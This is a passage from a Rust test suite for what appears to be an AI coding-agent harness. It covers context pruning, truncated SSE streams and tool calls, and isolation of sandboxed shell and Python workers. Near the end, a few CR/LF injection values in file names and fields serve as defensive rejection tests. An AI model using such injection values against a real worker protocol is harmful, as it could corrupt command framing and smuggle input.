            s5 > s20 && s20 > s33,
            "INV8 regime ordering violated for del={del}, rew={rew}: s5={s5}, s20={s20}, s33={s33}"
        );
    }

    // Cooldown regime verification: at turns_since_prune=14 and act=75k, 5:1 prunes while 33:1 waits!
    let ms_mid = build_transcript(0, 26, 3_000); // ~78k in Tier-2
    let mut c5 = EpochController::default();
    c5.turns_since_fold = 14;
    c5.prunes = 1;
    c5.turns_since_prune = 14;
    let mut c33 = EpochController::default();
    c33.turns_since_fold = 14;
    c33.prunes = 1;
    c33.turns_since_prune = 14;
    let p5 = c5.plan(&ep_5, &settings, 180_000, 100, 1.0, None, true, false, &ms_mid, est);
    let p33 = c33.plan(&ep_33, &settings, 180_000, 100, 1.0, None, true, false, &ms_mid, est);
    assert!(plan_has_prune(&p5), "5:1 regime must schedule prune at 14 turns / 78k act");
    assert!(!plan_has_prune(&p33), "33:1 regime must NOT prune at 14 turns / 78k act");

    // Verify plan_stale_for_test actually picks stale duplicated reads and produces valid stubs.
    let tail_mid = tier2_tail_start(&ms_mid, 2, OBS_PRUNE_KEEP_TURNS, OBS_PRUNE_KEEP_MIN_TOKENS, 1.0, est);
    let picked = plan_stale_for_test(&proj, &ep_5, &ms_mid, (2, tail_mid), (20, false), 1.0, est);
    assert!(picked.is_some(), "5:1 regime must find stale repeated read_file picks");
    let (picks, saved) = picked.unwrap();
    assert!(saved >= 16_000 && !picks.is_empty());
    let mut ms_apply = ms_mid.clone();
    let mut rc = ReadCache::new(&proj);
    apply_stale_for_test(&proj, &mut ms_apply, 2, picks, &mut rc);
    assert!(ms_apply.iter().any(is_obs_prune_stub));
}

// ---------------------------------------------------------------------------
// PROOF 9: Wire SSE Cut & EOF Truncation Soundness (Inv 9)
// ---------------------------------------------------------------------------

#[tokio::test]
async fn proof_inv9_wire_sse_cut_and_eof_truncation_soundness() {
    let mut rng = SplitMix64::new(0x9009_beef_1234_5678);

    // 9A. CE-9A: `finish_reason == "length"` MUST NEVER fabricate "{}" on empty tool args
    // (across non-streaming JSON & SSE streaming), AND batch execution blocks ALL incomplete calls!
    for trial in 0..40 {
        let n_calls = rng.range(1, 6);
        let mut tcs_json = Vec::with_capacity(n_calls);
        let mut empty_mask = Vec::with_capacity(n_calls);
        for i in 0..n_calls {
            let is_empty = i == n_calls - 1 || rng.bool();
            empty_mask.push(is_empty);
            let args = if is_empty { "" } else { "{\"path\":\"a.rs\"}" };
            tcs_json.push(json!({
                "id": format!("tc_{trial}_{i}"),
                "type": "function",
                "function": { "name": "read_file", "arguments": args }
            }));
        }
        let body_cut = json!({
            "choices": [{
                "message": { "content": "", "tool_calls": tcs_json },
                "finish_reason": "length"
            }]
        });
        let (res_cut, _) = parse_complete_for_test(&body_cut).unwrap();
        assert_eq!(res_cut.finish_reason, "length");
        assert_eq!(res_cut.tool_calls.len(), n_calls);
        for (i, &was_empty) in empty_mask.iter().enumerate() {
            if was_empty {
                assert_eq!(
                    res_cut.tool_calls[i].function.arguments, "",
                    "INV9 CE-9A counterexample at trial {trial} call {i}: length-cut fabricated '{{}}'"
                );
            }
        }

        // SSE stream check: `finish_reason == "length"` NEVER fabricates "{}" on empty tool args,
        // whereas `finish_reason == "tool_calls"` normalizes empty args cleanly to "{}"!
        if trial < 8 {
            let mk_sse_tcs = |fin: &str| {
                let d0 = json!({"choices":[{"delta":{"tool_calls": tcs_json.iter().enumerate().map(|(i, tc)| {
                    let mut m = tc.clone();
                    m.as_object_mut().unwrap().insert("index".into(), json!(i));
                    m
                }).collect::<Vec<_>>()}, "finish_reason": null}]});
                let d1 = json!({"choices":[{"delta":{}, "finish_reason": fin}]});
                let body = format!("data: {d0}\n\ndata: {d1}\n\ndata: [DONE]\n\n");
                format!(
                    "HTTP/1.1 200 OK\r\nContent-Type: text/event-stream\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
                    body.len()
                )
            };
            let cancel_tc = Arc::new(CancelToken::default());
            let (u_cut, _) = spawn_recording_once(mk_sse_tcs("length"));
            let res_sse_cut = ChatClient::new(u_cut, None, "m".into(), None, 1024)
                .stream_chat(&[ChatMessage::user("hi")], 256, "[]", cancel_tc.clone(), |_| {})
                .await
                .unwrap();
            for (i, &was_empty) in empty_mask.iter().enumerate() {
                if was_empty {
                    assert_eq!(
                        res_sse_cut.tool_calls[i].function.arguments, "",
                        "INV9 CE-9A SSE counterexample at trial {trial} call {i}: length-cut fabricated '{{}}'"
                    );
                }
            }
            let (u_ok, _) = spawn_recording_once(mk_sse_tcs("tool_calls"));
            let res_sse_ok = ChatClient::new(u_ok, None, "m".into(), None, 1024)
                .stream_chat(&[ChatMessage::user("hi")], 256, "[]", cancel_tc, |_| {})
                .await
                .unwrap();
            for (i, &was_empty) in empty_mask.iter().enumerate() {
                if was_empty {
                    assert_eq!(res_sse_ok.tool_calls[i].function.arguments, "{}");
                }
            }
        }
    }

    // CE-9A live batch check: length-cut batch blocks ALL incomplete calls AND last call without executing live!
    {
        let td = TempDir::new("inv9-ce9a-batch");
        let (data, proj) = (td.path().join("data"), td.path().join("proj"));
        fs::create_dir_all(&proj).unwrap();
        let (core, _rx) = Core::new(data).unwrap();
        let sid = sessions::create(&core, proj.display().to_string()).unwrap().id;
        let reg = Arc::new(Registry::build(&core.data_dir, &proj));
        let canon = fs::canonicalize(&proj).unwrap();
        let marker = proj.join("must_not_exist.txt");
        let calls = vec![
            make_tool_call("c0", "write_file", ""), // empty args
            make_tool_call("c1", "write_file", r#"{"path":"must_not_exist.txt","content":"cut"#), // truncated JSON
            make_tool_call(
                "c2",
                "write_file",
                r#"{"path":"must_not_exist.txt","content":"last_call"}"#,
            ), // last call in length-cut batch
        ];
        let mut hooks = Hooks::default();
        let mut perms = TurnPermissions::new(Permissions::default());
        let mut mode = ApprovalMode::Auto;
        let mut usage = TurnUsage::default();
        let mut rc = ReadCache::new(&proj);
        let mut cl = ClosingCheck::new(&proj);
        let mut chg = ChangeWatch::new(&core, &proj);
        let mut creds = Vec::new();
        let mut msgs = Vec::new();
        let cancel = Arc::new(CancelToken::default());

        let ctx = ToolRoundCtx {
            core: &core,
            sid: &sid,
            reg: &reg,
            root: &proj,
            canon: &canon,
            caps: OutputCaps::default(),
            cancel: &cancel,
            hooks: &mut hooks,
            perms: &mut perms,
            mode: &mut mode,
            par: 4,
            usage: &mut usage,
            rc: &mut rc,
            cl: &mut cl,
            chg: &mut chg,
            creds: &mut creds,
            cut: Some((4096, Some(4096))),
            msgs: &mut msgs,
        };
        ctx.execute(&calls, false, false).await;
        assert_eq!(msgs.len(), 3);
        for (i, m) in msgs.iter().enumerate() {
            let body = m.content.as_deref().unwrap_or("");
            assert!(
                body.contains("reached the output limit"),
                "INV9 CE-9A counterexample: call {i} in length-cut batch was not blocked: {body}"
            );
        }
        assert!(
            !marker.exists(),
            "INV9 CE-9A counterexample: blocked cut call executed side effect on disk!"
        );
    }

    // 9B. CE-9B: Complete trailing EOF JSON / `[DONE]` flushed cleanly, while mid-line truncated EOF
    // fails as interrupted/truncated (NEVER silently succeeding as clean stop!).
    let cancel = Arc::new(CancelToken::default());
    // 1) Complete JSON line at EOF without trailing '\n' (15 random payloads) -> MUST flush & return finish_reason == "stop"!
    for trial in 0..15 {
        let text = format!("eof-ok-{trial}-{}", rng.ascii(4, 24));
        let sse = format!(
            "data: {{\"choices\":[{{\"delta\":{{\"content\":\"{text}\"}},\"finish_reason\":\"stop\"}}]}}"
        );
        let http = format!(
            "HTTP/1.1 200 OK\r\nContent-Type: text/event-stream\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{sse}",
            sse.len()
        );
        let (url, _rx) = spawn_recording_once(http);
        let client = ChatClient::new(url, None, "m".into(), None, 1024);
        let res = client
            .stream_chat(&[ChatMessage::user("hi")], 256, "[]", cancel.clone(), |_| {})
            .await
            .unwrap();
        assert_eq!(
            (res.content.as_str(), res.finish_reason.as_str()),
            (text.as_str(), "stop"),
            "INV9 CE-9B counterexample: complete EOF JSON line without trailing newline was dropped"
        );
    }

    // 2) Complete `data: [DONE]` at EOF without trailing '\n' after content delta -> MUST flush cleanly!
    {
        let sse = "data: {\"choices\":[{\"delta\":{\"content\":\"done-no-nl\"},\"finish_reason\":\"stop\"}]}\n\ndata: [DONE]";
        let http = format!(
            "HTTP/1.1 200 OK\r\nContent-Type: text/event-stream\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{sse}",
            sse.len()
        );
        let (url, _rx) = spawn_recording_once(http);
        let client = ChatClient::new(url, None, "m".into(), None, 1024);
        let res = client
            .stream_chat(&[ChatMessage::user("hi")], 256, "[]", cancel.clone(), |_| {})
            .await
            .unwrap();
        assert_eq!(res.content, "done-no-nl");
        assert_eq!(res.finish_reason, "stop");
    }

    // 3) Mid-line truncated JSON at EOF across random cut offsets -> MUST NEVER succeed as clean stop!
    // Use Responses / Chat with a single-shot server that serves a truncated SSE frame without finish_reason/[DONE],
    // then closes connection: client retries and hits truncated/interrupted failure (NOT finish_reason=="stop"!).
    let full_delta = "data: {\"choices\":[{\"delta\":{\"content\":\"partial_abc_123\"},\"finish_reason\":null}]}";
    for cut_at in [10usize, 22, 37, 51, full_delta.len() - 1] {
        let broken_sse = format!(
            "data: {{\"choices\":[{{\"delta\":{{\"content\":\"head \"}},\"finish_reason\":null}}]}}\n\n{}",
            &full_delta[..cut_at]
        );
        let http = format!(
            "HTTP/1.1 200 OK\r\nContent-Type: text/event-stream\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{broken_sse}",
            broken_sse.len()
        );
        // After 1st truncated response, TCP listener drops so retry ends quickly without waiting 3 attempts.
        let (url, _rx) = spawn_recording_once(http);
        let client = ChatClient::new(url, None, "m".into(), None, 1024);
        let mut saw_retry = false;
        let out = client
            .stream_chat(&[ChatMessage::user("hi")], 256, "[]", cancel.clone(), |d| {
                if matches!(d, StreamDelta::Retry { .. }) {
                    saw_retry = true;
                }
            })
            .await;
        match out {
            Ok(r) => panic!(
                "INV9 CE-9B counterexample at cut_at={cut_at}: mid-line truncated EOF succeeded as Ok(finish_reason={:?}, content={:?})",
                r.finish_reason, r.content
            ),
            Err(_) => {
                assert!(
                    saw_retry,
                    "INV9 CE-9B: mid-line truncated EOF should have been classified as Unfinished::Interrupted and retried"
                );
            }
        }
    }
}

// ---------------------------------------------------------------------------
// PROOF 10: Warm Worker Isolation, FD/Nonce, /dev/shm & Reload (Inv 10)
// ---------------------------------------------------------------------------

#[tokio::test]
async fn proof_inv10_warm_worker_isolation_fd_nonce_and_reload() {
    let td = TempDir::new("inv10-worker");
    let (data, root) = (td.path().join("data"), td.path().join("proj"));
    fs::create_dir_all(&data).unwrap();
    fs::create_dir_all(&root).unwrap();
    let cancel = Arc::new(CancelToken::default());
    let caps = OutputCaps::default();

    // 10A. CE-10A: Zero `/dev/shm/omx-*` leaks across normal, background-leak, timeout, and cancelled shell/bash runs!
    #[cfg(unix)]
    {
        let shm_base = if Path::new("/dev/shm").is_dir() {
            Path::new("/dev/shm")
        } else {
            Path::new("/tmp")
        };
        let my_pid = std::process::id();
        let sh_pfx = format!("omx-sh-{my_pid}-");
        let shin_pfx = format!("omx-shin-{my_pid}-");
        let list_leaks = || -> Vec<String> {
            fs::read_dir(shm_base)
                .into_iter()
                .flatten()
                .flatten()
                .filter_map(|e| {
                    let n = e.file_name().to_string_lossy().into_owned();
                    (n.starts_with(&sh_pfx) || n.starts_with(&shin_pfx)).then_some(n)
                })
                .collect()
        };

        // 1) Background child leak prevention in SH_RUNNER
        let sh_bg = root.join("bg_leak.sh");
        let sh_clean = root.join("clean.sh");
        fs::write(&sh_bg, "(sleep 0.05; echo BG_LEAK_TOKEN) &\necho call_1\n").unwrap();
        fs::write(&sh_clean, "sleep 0.12\necho call_2\n").unwrap();
        let r1 = worker::call_tool(
            WorkerKind::Shell,
            "bg",
            &sh_bg,
            "s1",
            &json!({}),
            &[],
            &data,
            &root,
            10,
            caps,
            cancel.clone(),
            None,
            None,
        )
        .await
        .unwrap();
        assert!(r1.ok && r1.output.contains("call_1"));
        let r2 = worker::call_tool(
            WorkerKind::Shell,
            "cl",
            &sh_clean,
            "s2",
            &json!({}),
            &[],
            &data,
            &root,
            10,
            caps,
            cancel.clone(),
            None,
            None,
        )
        .await
        .unwrap();
        assert!(
            r2.ok && r2.output.trim() == "call_2" && !r2.output.contains("BG_LEAK_TOKEN"),
            "INV10 CE-10A counterexample: background stdout leaked into next call: {:?}",
            r2.output
        );

        // 2) Bash worker normal run
        let bash_ok = root.join("ok.bash");
        fs::write(&bash_ok, "IFS= read -r x\necho \"bash:$x\"\n").unwrap();
        let rb = worker::call_tool(
            WorkerKind::Bash,
            "bk",
            &bash_ok,
            "b1",
            &json!({"k": "v"}),
            &[],
            &data,
            &root,
            10,
            caps,
            cancel.clone(),
            None,
            None,
        )
        .await
        .unwrap();
        assert!(rb.ok && rb.output.contains("bash:"));

        // 3) Timeout run (using short_seconds so timeout completes in ~50ms!)
        {
            let _short = short_seconds(Duration::from_millis(50));
            let sh_slow = root.join("slow.sh");
            fs::write(&sh_slow, "sleep 5\necho late\n").unwrap();
            let rt = worker::call_tool(
                WorkerKind::Shell,
                "slow",
                &sh_slow,
                "t1",
                &json!({}),
                &[],
                &data,
                &root,
                1,
                caps,
                cancel.clone(),
                None,
                None,
            )
            .await
            .unwrap();
            assert!(!rt.ok, "timeout shell call must fail");
        }

        // 4) Cancelled run
        {
            let sh_c = root.join("canc.sh");
            fs::write(&sh_c, "sleep 5\n").unwrap();
            let tok = Arc::new(CancelToken::default());
            let tok2 = tok.clone();
            tokio::spawn(async move {
                tokio::time::sleep(Duration::from_millis(40)).await;
                tok2.cancel();
            });
            let rc = worker::call_tool(
                WorkerKind::Shell,
                "canc",
                &sh_c,
                "c1",
                &json!({}),
                &[],
                &data,
                &root,
                10,
                caps,
                tok,
                None,
                None,
            )
            .await
            .unwrap();
            assert!(!rc.ok);
        }

        let mut leaks = list_leaks();
        if !leaks.is_empty() {
            tokio::time::sleep(Duration::from_millis(150)).await;
            let later = list_leaks();
            leaks.retain(|p| later.contains(p));
        }
        assert!(
            leaks.is_empty(),
            "INV10 CE-10A counterexample: leaked /dev/shm/omx-* files: {leaks:?}"
        );
    }

    // 10B. CE-10D: Pooled worker EOF transparent retry (fresh worker crash fails cleanly,
    // stale pooled worker dying with EOF respawns once and succeeds transparently!).
    {
        let eof_py = root.join("eof_once.py");
        let marker = root.join("eof_state.txt");
        fs::write(
            &eof_py,
            r#"import os
def run(marker: str):
    if not os.path.exists(marker):
        open(marker, 'w').write('armed')
        return f'pid1:{os.getpid()}'
    if open(marker).read() == 'armed':
        open(marker, 'w').write('crashed')
        os._exit(0)
    return f'pid2:{os.getpid()}'
"#,
        )
        .unwrap();
        let mstr = marker.to_string_lossy().into_owned();
        let w1 = worker::call_tool(
            WorkerKind::Python,
            "eof_t",
            &eof_py,
            "e1",
            &json!({"marker": mstr}),
            &[],
            &data,
            &root,
            15,
            caps,
            cancel.clone(),
            None,
            None,
        )
        .await
        .unwrap();
        assert!(w1.ok && w1.output.starts_with("pid1:"), "w1={}", w1.output);
        let pid1 = w1.output.strip_prefix("pid1:").unwrap().trim().to_string();

        // Call 2 pulls pooled worker <pid1>, which executes os._exit(0) AFTER receiving
        // the request -> MUST NOT silently retry side effects twice; MUST kill worker and
        // return EOF cleanly, then Call 3 MUST transparently spawn a fresh worker (<pid2 != pid1>)!
        let w2 = worker::call_tool(
            WorkerKind::Python,
            "eof_t",
            &eof_py,
            "e1",
            &json!({"marker": mstr}),
            &[],
            &data,
            &root,
            15,
            caps,
            cancel.clone(),
            None,
            None,
        )
        .await
        .unwrap();
        assert!(
            !w2.ok && w2.output.contains("EOF"),
            "INV10 CE-10D: mid-request crash must report EOF rather than double-executing: {}",
            w2.output
        );
        let w3 = worker::call_tool(
            WorkerKind::Python,
            "eof_t",
            &eof_py,
            "e1",
            &json!({"marker": mstr}),
            &[],
            &data,
            &root,
            15,
            caps,
            cancel.clone(),
            None,
            None,
        )
        .await
        .unwrap();
        assert!(
            w3.ok && w3.output.starts_with("pid2:"),
            "INV10 CE-10D counterexample: post-crash respawn did not succeed: {}",
            w3.output
        );
        let pid2 = w3.output.strip_prefix("pid2:").unwrap().trim().to_string();
        assert_ne!(pid1, pid2, "CE-10D respawned worker must have a new PID");
    }

    // 10C. CE-10C: `py` `_reload` detects same-size same-mtime inode change (`st_ino`) & auto-refreshes `ns`,
    // and `_reset` fully evicts workspace modules + restores `sys.path`.
    let slot: PySlot = tokio::sync::Mutex::new(None);
    {
        let pkg = root.join("invpkg");
        fs::create_dir_all(&pkg).unwrap();
        fs::write(pkg.join("__init__.py"), "from .sub import VAL\n").unwrap();
        fs::write(pkg.join("sub.py"), "VAL = 111\n").unwrap();

        let p1 = worker::call_py(
            &slot,
            ("import invpkg\nimport invpkg.sub\n(invpkg.VAL, invpkg.sub.VAL)", false, 15),
            (&data, &root),
            caps,
            cancel.clone(),
        )
        .await;
        assert!(p1.ok && p1.output.contains("(111, 111)"), "p1={}", p1.output);

        // Atomic rename replacement with IDENTICAL size (10 B) and IDENTICAL mtime -> only st_ino changes!
        let sub_p = pkg.join("sub.py");
        let tmp_p = pkg.join("sub.py.tmp");
        let orig_mtime = fs::metadata(&sub_p).unwrap().modified().unwrap();
        fs::write(&tmp_p, "VAL = 222\n").unwrap();
        #[cfg(unix)]
        {
            use std::os::unix::ffi::OsStrExt;
            let secs = orig_mtime.duration_since(UNIX_EPOCH).unwrap();
            let ts = [
                libc::timespec {
                    tv_sec: secs.as_secs() as _,
                    tv_nsec: secs.subsec_nanos() as _,
                },
                libc::timespec {
                    tv_sec: secs.as_secs() as _,
                    tv_nsec: secs.subsec_nanos() as _,
                },
            ];
            let cp = std::ffi::CString::new(tmp_p.as_os_str().as_bytes()).unwrap();
            unsafe { libc::utimensat(libc::AT_FDCWD, cp.as_ptr(), ts.as_ptr(), 0) };
        }
        fs::rename(&tmp_p, &sub_p).unwrap();

        // NO `import` statement in next cell — ns['invpkg'] & invpkg.sub MUST refresh automatically!
        let p2 = worker::call_py(
            &slot,
            ("(invpkg.VAL, invpkg.sub.VAL)", false, 15),
            (&data, &root),
            caps,
            cancel.clone(),
        )
        .await;
        assert!(
            p2.ok && p2.output.contains("[py: reloaded") && p2.output.contains("(222, 222)"),
            "INV10 CE-10C counterexample: st_ino reload / ns refresh failed: {}",
            p2.output
        );

        // `_reset` full eviction of workspace modules & sys.path restoration!
        let _ = worker::call_py(
            &slot,
            ("sys.path.insert(0, '/tmp/inv10-extra')", false, 15),
            (&data, &root),
            caps,
            cancel.clone(),
        )
        .await;
        let pr = worker::call_py(
            &slot,
            (
                "('invpkg' in sys.modules, 'invpkg.sub' in sys.modules, '/tmp/inv10-extra' in sys.path)",
                true,
                15,
            ),
            (&data, &root),
            caps,
            cancel.clone(),
        )
        .await;
        assert!(
            pr.ok && pr.output.contains("(False, False, False)"),
            "INV10 CE-10C counterexample: _reset did not fully evict modules/path: {}",
            pr.output
        );
    }

    // 10D. PY_REPL high FD isolation (>= 64), 16 MiB capture cap, and `fork()` isolation!
    #[cfg(target_os = "linux")]
    {
        // High FD isolation: protocol pipe FDs must live at >= 64 (not 0/1/2), and user writing to fd 1/2
        // MUST go to capture file without corrupting the protocol channel.
        let r_fd = worker::call_py(
            &slot,
            (
                r#"import os
def _is_pipe(f):
    try:
        return os.readlink(f'/proc/self/fd/{f}').startswith('pipe:')
    except OSError:
        return False
pipes = [int(f) for f in os.listdir('/proc/self/fd') if f.isdigit() and _is_pipe(f)]
(len(pipes) >= 2, all(fd >= 64 for fd in pipes))"#,
                false,
                15,
            ),
            (&data, &root),
            caps,
            cancel.clone(),
        )
        .await;
        assert!(
            r_fd.ok && r_fd.output.contains("(True, True)"),
            "INV10 counterexample: PY_REPL control pipes leaked below FD 64: {}",
            r_fd.output
        );
    }

    // 16 MiB output cap: writing 17 MiB hits RLIMIT_FSIZE (EFBIG) cleanly without OOM/kill,
    // reports "(capped at 16 MiB)", caps spill log to <= 16 MiB + 128B, and leaves warm worker healthy!
    {
        let r_cap = worker::call_py(
            &slot,
            ("sys.stdout.write('A' * (17 * 1024 * 1024)); 'cap_done'", false, 15),
            (&data, &root),
            caps,
            cancel.clone(),
        )
        .await;
        assert!(
            !r_cap.ok && r_cap.process_truncated && r_cap.output.contains("(capped at 16 MiB)"),
            "INV10 counterexample: PY_REPL 16 MiB cap not enforced: ok={} trunc={} head={}",
            r_cap.ok,
            r_cap.process_truncated,
            &r_cap.output[..r_cap.output.len().min(200)]
        );
        if let Some(log_p) = crate::tools::extract_spill_log_path(&r_cap.output) {
            let sz = fs::metadata(log_p).unwrap().len();
            assert!(
                sz <= 16 * 1024 * 1024 + 128,
                "INV10 counterexample: spill log exceeded 16 MiB cap: {sz}"
            );
        }
        let r_after = worker::call_py(&slot, ("40 + 2", false, 15), (&data, &root), caps, cancel.clone()).await;
        assert!(r_after.ok && r_after.output.trim() == "42", "worker unhealthy after 16 MiB cap: {}", r_after.output);
    }

    // `fork()` isolation: child sleeps 5s while parent exits immediately -> if child inherited pfd,
    // call_py would hang 5s; with `register_at_fork(after_in_child=_aft_fork)`, EOF arrives in < 1.5s!
    #[cfg(unix)]
    {
        let t0 = Instant::now();
        let r_fork_crash = worker::call_py(
            &slot,
            (
                "import time\npid = os.fork()\nif pid == 0:\n time.sleep(5)\n os._exit(0)\nos._exit(1)",
                false,
                15,
            ),
            (&data, &root),
            caps,
            cancel.clone(),
        )
        .await;
        assert!(
            !r_fork_crash.ok
                && r_fork_crash.output.contains("EOF")
                && t0.elapsed() < Duration::from_secs(2),
            "INV10 counterexample: forked child inherited protocol pipe FD! elapsed={:?}, out={}",
            t0.elapsed(),
            r_fork_crash.output
        );
    }

    // Verify shell framing rejects CR/LF injection cleanly (protocol nonce/framing isolation).
    assert!(worker::shell_framing_bad_for_test(root.as_path(), "a\nb.sh", "", "{}"));
    assert!(worker::shell_framing_bad_for_test(root.as_path(), "a.sh", "img\rdir", "{}"));
    assert!(worker::shell_framing_bad_for_test(root.as_path(), "a.sh", "", "{\"a\":\"1\n2\"}"));
    assert!(!worker::shell_framing_bad_for_test(root.as_path(), "a.sh", "", "{\"a\":1}"));

    drop(slot);
}
